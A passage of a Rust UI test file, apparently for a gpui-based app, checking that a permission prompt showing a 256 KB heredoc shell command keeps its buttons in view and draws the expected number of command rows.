    drawn(cx, "\u{2026} 1 more line");
    drawn(cx, "perm-foot-risk");
}

#[gpui::test]
fn a_command_of_256_kb_leaves_its_buttons_in_sight(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let text = "a line of some words\n".repeat(12_500);
    incoming(
        &wb,
        cx,
        runs("r1", &format!("cat > a <<'E'\n{text}E\nrm b")),
    );
    answers_show(&wb, cx, "r1");
    first_line_shows(&wb, cx);
    drawn(cx, "perm-foot-risk");
    let rows = drawn(cx, "perm-step-1").size.height;
    let zoom = wb.read_with(cx, |t, _| t.camera.zoom);
    let rows = f32::from(rows) / zoom / clerse_theme::tokens::PERM_COMMAND_LINE;
    assert!((rows - 12_500.).abs() < 20., "{rows} rows");
}
